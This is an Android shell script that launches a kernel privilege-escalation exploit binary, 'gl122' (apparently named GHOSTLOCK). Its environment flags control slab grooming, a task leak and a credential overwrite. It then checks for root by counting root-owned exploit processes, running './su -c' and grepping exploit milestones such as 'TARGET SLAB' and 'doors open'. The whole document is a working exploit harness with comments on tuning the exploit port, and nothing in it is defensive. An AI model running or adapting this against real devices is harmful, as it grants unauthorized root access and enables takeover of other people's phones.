#!/system/bin/sh
# AFU candidate: keep the port's load-bearing pre-close flush (FLUSH=1), drop the
# ~1040-block presteal burst that sits exactly where upstream has NOTHING
# (between the pcp_shaping free and the target free).
cd /data/local/tmp || exit 1
L=/data/local/tmp/exp6_$$.log
rm -f "$L"
(GHOSTLOCK_TASK_LEAK=1 GHOSTLOCK_MAX_ATTEMPTS=2 GHOSTLOCK_W2_SECOND=realcred \
 GHOSTLOCK_FORCE_W1=1 GHOSTLOCK_FLUSH=1 GHOSTLOCK_PRESTEAL=0 \
 GHOSTLOCK_CHILD_EXIT_SECS=50 nohup ./gl122 >>"$L" 2>&1 </dev/null &)
sleep 58
echo "rootprocs=$(ps -A -o USER,NAME 2>/dev/null | grep -c '^root *gl')"
echo "rootprobe=[$(./su -c 'echo ROOT-OK' </dev/null 2>/dev/null | tail -1)]"
grep -aE 'reclaim:|pool\(|TARGET SLAB|prepare_kernel_page ok|route won|doors open' "$L" 2>/dev/null | tail -8
